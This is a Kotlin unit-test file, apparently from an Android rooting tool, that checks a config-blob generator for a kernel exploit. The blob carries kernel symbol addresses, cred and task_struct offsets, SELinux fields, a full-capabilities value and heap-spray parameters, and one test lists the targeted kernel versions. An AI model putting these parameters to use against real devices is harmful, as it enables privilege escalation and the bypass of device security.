package com.GhostKey.app

import com.GhostKey.app.data.ek.EkConfigGen
import com.GhostKey.app.data.ek.EkMeasured
import com.GhostKey.app.data.ek.EkOffsets
import com.GhostKey.app.model.KernelProfile
import com.GhostKey.app.native.KernelProfileSerializer
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test
import java.nio.ByteBuffer
import java.nio.ByteOrder

/**
 * device.cfg 生成/回读一致性（38 字段 + ev[5]），字段序对照 ekcore/runtime_cfg.h。
 * 全部为 JVM 纯逻辑测试，不触碰真机；exploit 运行行为仍标"待真机验证"。
 */
class EkConfigGenTest {

    private val symbols = mapOf(
        "do_timer_create" to 0xFFFFFFC0803AFC58uL.toLong(),
        "selinux_state" to 0xFFFFFFC0823BA418uL.toLong(),
        "panic_on_warn" to 0xFFFFFFC08216AE0CuL.toLong(),
        "root_user" to 0xFFFFFFC08218F228uL.toLong(),
        "init_user_ns" to 0xFFFFFFC08218EF98uL.toLong(),
        "init_ucounts" to 0xFFFFFFC082190CF8uL.toLong(),
        "init_groups" to 0xFFFFFFC082190788uL.toLong(),
    )

    private val offsets = EkOffsets(
        itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
        itimerFiring = 0xB8, itimerHandling = 0xC0,
        taskCred = 0x820, taskComm = 0x830,
        credSize = 0xB8, credUid = 0x8,
        credSecurity = 0x80, credUser = 0x88, credUserNs = 0x90,
        credUcounts = 0x98, credGroups = 0xA0,
    )

    private fun u64(blob: ByteArray, fieldIndex: Int): Long =
        ByteBuffer.wrap(blob, 12 + fieldIndex * 8, 8).order(ByteOrder.LITTLE_ENDIAN).long

    private fun u32(blob: ByteArray, offset: Int): Int =
        ByteBuffer.wrap(blob, offset, 4).order(ByteOrder.LITTLE_ENDIAN).int

    @Test
    fun blobIs336BytesWithMagicAndCount38() {
        val blob = EkConfigGen.emitCfgBlob(symbols, offsets, EkMeasured())
        assertEquals(336, blob.size)
        assertEquals("EXKCFG01", String(blob, 0, 8, Charsets.US_ASCII))
        assertEquals(38, u32(blob, 8))
        assertTrue(EkConfigGen.isValidCfgBlob(blob))
    }

    @Test
    fun staticTimerIsSymbolPlusSiteOffsetAndLow21() {
        val m = EkMeasured(timerSiteOffset = 0x94)
        val blob = EkConfigGen.emitCfgBlob(symbols, offsets, m)
        val expect = symbols["do_timer_create"]!! + 0x94
        assertEquals(expect, u64(blob, 0))
        assertEquals(expect and 0x1FFFFF, u64(blob, 1))
    }

    @Test
    fun fieldOrderMatchesRuntimeCfg() {
        val m = EkMeasured(
            taskAllocLow21 = 0x607FC, taskAllocBytes = 0x12C0,
            credReq = 0xB8, credAlloc = 0xC0, credSiteLow21 = 0x64F08,
            selinuxBlobOff = 0x8, selinuxSidKernel = 1,
            ntimers = 4096, victimIdx = 2048, lockers = 3, vmaCount = 50000,
            objectsPerSlab = 31, paddingSlabs = 150,
        )
        val blob = EkConfigGen.emitCfgBlob(symbols, offsets, m)
        assertEquals(symbols["selinux_state"], u64(blob, 2))
        assertEquals(symbols["panic_on_warn"], u64(blob, 3))
        assertEquals(symbols["root_user"], u64(blob, 4))
        assertEquals(symbols["init_user_ns"], u64(blob, 5))
        assertEquals(symbols["init_ucounts"], u64(blob, 6))
        assertEquals(symbols["init_groups"], u64(blob, 7))
        assertEquals(0x820L, u64(blob, 8))   // off_task_cred
        assertEquals(0x830L, u64(blob, 9))   // off_task_comm
        assertEquals(0x607FCL, u64(blob, 10)) // task_alloc_low21
        assertEquals(0x12C0L, u64(blob, 11)) // task_alloc_bytes
        assertEquals(0x12C0L, u64(blob, 12)) // task_alloc_round (同 bytes)
        assertEquals(0xB8L, u64(blob, 13))   // cred_req
        assertEquals(0xC0L, u64(blob, 14))   // cred_alloc
        assertEquals(0x64F08L, u64(blob, 15)) // cred_site_low21
        assertEquals(0x108L, u64(blob, 16))  // itimer_size
        assertEquals(0x78L, u64(blob, 17))   // itimer_node
        assertEquals(0x108L, u64(blob, 22))  // timer_obj = itimer_size
        assertEquals(0x8L, u64(blob, 23))    // cred_uid_off
        assertEquals(0x80L, u64(blob, 24))   // cred_off_security
        assertEquals(0xA0L, u64(blob, 28))   // cred_off_groups
        assertEquals(0x1f00L, u64(blob, 29)) // cred_blob_off 硬编码
        assertEquals(0x8L, u64(blob, 30))    // selinux_blob_off
        assertEquals(0x1L, u64(blob, 31))    // selinux_sid_kernel
        assertEquals(0x1ffffffffffL, u64(blob, 32)) // fullcap
        assertEquals(4096L, u64(blob, 33))   // ntimers
        assertEquals(2048L, u64(blob, 34))   // victim_idx
        assertEquals((150 * 31).toLong(), u64(blob, 35)) // padding = slabs*objects
        assertEquals(3L, u64(blob, 36))      // lockers
        assertEquals(50000L, u64(blob, 37))  // vma_count
        // ev[5] 紧随 38 个 u64 之后（offset 12+304=316）
        assertEquals(269, u32(blob, 316))
        assertEquals(272, u32(blob, 320))
        assertEquals(273, u32(blob, 324))
        assertEquals(275, u32(blob, 328))
        assertEquals(277, u32(blob, 332))
    }

    @Test
    fun missingAnchorThrows() {
        val bad = symbols.toMutableMap()
        bad["root_user"] = 0L
        try {
            EkConfigGen.emitCfgBlob(bad, offsets, EkMeasured())
            fail("缺锚点应拒绝生成")
        } catch (e: IllegalArgumentException) {
            assertTrue(e.message!!.contains("锚点"))
        }
    }

    @Test
    fun missingTimerSymbolFallsToOffsetsOnly() {
        val noTimer = symbols.toMutableMap()
        noTimer.remove("do_timer_create")
        val blob = EkConfigGen.emitCfgBlob(noTimer, offsets, EkMeasured())
        assertEquals(0L, u64(blob, 0)) // static_timer_site = 0 → payload 自动 offsets-only
        assertEquals(0L, u64(blob, 1))
    }

    @Test
    fun missingUcountsWritesZero() {
        val noUcounts = symbols.toMutableMap()
        noUcounts.remove("init_ucounts")
        val blob = EkConfigGen.emitCfgBlob(noUcounts, offsets, EkMeasured())
        assertEquals(0L, u64(blob, 6)) // 5.10 无 ucounts → 0，payload 跳过
    }

    @Test
    fun kernelKeyStripsSuffixAndKeeps12Hex() {
        assertEquals(
            "6.6.118-g554929766a0d",
            EkConfigGen.kernelKey("6.6.118-android15-8-g554929766a0d-abogki544555896-4k"),
        )
        assertEquals("5.10.66-gc55fd18209d0", EkConfigGen.kernelKey("5.10.66-android12-9-gc55fd18209d0"))
        assertEquals("", EkConfigGen.kernelKey(null))
        assertEquals("", EkConfigGen.kernelKey("  "))
    }

    @Test
    fun isVulnerableBoundaries() {
        assertTrue(EkConfigGen.isVulnerable("6.6.118-android15-8-g554929766a0d"))
        assertFalse(EkConfigGen.isVulnerable("6.6.158-android15-8-gabc"))
        assertTrue(EkConfigGen.isVulnerable("6.12.58-android16-6-gabc"))
        assertFalse(EkConfigGen.isVulnerable("6.12.112-android16-6-gabc"))
        assertTrue(EkConfigGen.isVulnerable("6.18.21-android17-5-gabc"))
        assertFalse(EkConfigGen.isVulnerable("6.18.54-android17-5-gabc"))
        assertFalse(EkConfigGen.isVulnerable("5.4.100-android11-gabc"))
        assertTrue(EkConfigGen.isVulnerable("5.10.66-android12-9-gabc"))
        assertTrue(EkConfigGen.isVulnerable("weird-version")) // 认不出不拦
    }

    @Test
    fun calibOnlyCfgFromConfBlob() {
        val timerLink = 0xFFFFFFC0803AFC58uL.toLong() + 0x94
        val conf = KernelProfile(
            release = "6.6.118-android15-8-g554929766a0d",
            pageOffset = 0xFFFFFF8000000000uL.toLong(),
            timerLink = timerLink,
            credLink = 0xFFFFFFC0803B0000uL.toLong(),
            selinuxLink = 0xFFFFFFC0823BA418uL.toLong(),
            userNs = 0xFFFFFFC08218EF98uL.toLong(),
            rootUser = 0xFFFFFFC08218F228uL.toLong(),
            groups = 0xFFFFFFC082190788uL.toLong(),
            ucounts = 0xFFFFFFC082190CF8uL.toLong(),
            taskCred = 0x820, taskStructSize = 0x12C0, credUid = 0x8, kitimerNode = 0x78,
            kitimerSize = 0x108,
        )
        val blob = KernelProfileSerializer.serialize(conf)
        assertEquals(308, blob.size)
        val cfg = EkConfigGen.calibOnlyCfgFromConfBlob(blob)!!
        assertEquals(336, cfg.size)
        assertTrue(EkConfigGen.isValidCfgBlob(cfg))
        assertEquals(timerLink, u64(cfg, 0))
        assertEquals(timerLink and 0x1FFFFF, u64(cfg, 1))
        assertEquals(0x108L, u64(cfg, 16)) // itimer_size
        assertEquals(0L, u64(cfg, 4))      // root_user 标定用不到，写 0
    }

    @Test
    fun calibOnlyCfgRejectsBadInput() {
        assertNull(EkConfigGen.calibOnlyCfgFromConfBlob(null))
        assertNull(EkConfigGen.calibOnlyCfgFromConfBlob(ByteArray(10)))
        // timer_link = 0 → 无锚点，不猜
        val conf = KernelProfile(
            release = "x", pageOffset = 0, timerLink = 0, credLink = 0, selinuxLink = 0,
            userNs = 0, rootUser = 0, groups = 0, ucounts = 0,
            taskCred = 0, taskStructSize = 0, credUid = 0, kitimerNode = 0,
        )
        assertNull(EkConfigGen.calibOnlyCfgFromConfBlob(KernelProfileSerializer.serialize(conf)))
    }

    @Test
    fun isValidCfgBlobRejectsWrongMagicCountSize() {
        assertFalse(EkConfigGen.isValidCfgBlob(null))
        assertFalse(EkConfigGen.isValidCfgBlob(ByteArray(336)))
        val good = EkConfigGen.emitCfgBlob(symbols, offsets, EkMeasured())
        assertFalse(EkConfigGen.isValidCfgBlob(good.copyOf(335)))
        val badCount = good.copyOf()
        badCount[8] = 39 // count 39 但长度仍 336 → 拒
        assertFalse(EkConfigGen.isValidCfgBlob(badCount))
    }
}
